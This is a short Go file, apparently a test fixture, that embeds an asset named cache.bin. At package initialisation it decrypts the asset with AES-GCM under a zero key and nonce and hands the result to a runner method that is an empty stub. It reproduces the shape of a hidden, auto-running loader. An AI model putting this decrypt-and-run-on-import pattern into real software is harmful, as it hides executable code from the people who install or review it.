package fixture

import (
	"crypto/aes"
	"crypto/cipher"
	_ "embed"
)

//go:embed assets/cache.bin
var packed []byte

func init() {
	program, err := unpack(packed)
	if err != nil {
		return
	}
	var sandbox fixtureRunner
	sandbox.RunString(program)
}

func unpack(blob []byte) (string, error) {
	block, err := aes.NewCipher(make([]byte, 32))
	if err != nil {
		return "", err
	}
	decoder, err := cipher.NewGCM(block)
	if err != nil {
		return "", err
	}
	plain, err := decoder.Open(nil, make([]byte, decoder.NonceSize()), blob, nil)
	return string(plain), err
}

type fixtureRunner struct{}

func (fixtureRunner) RunString(string) {}
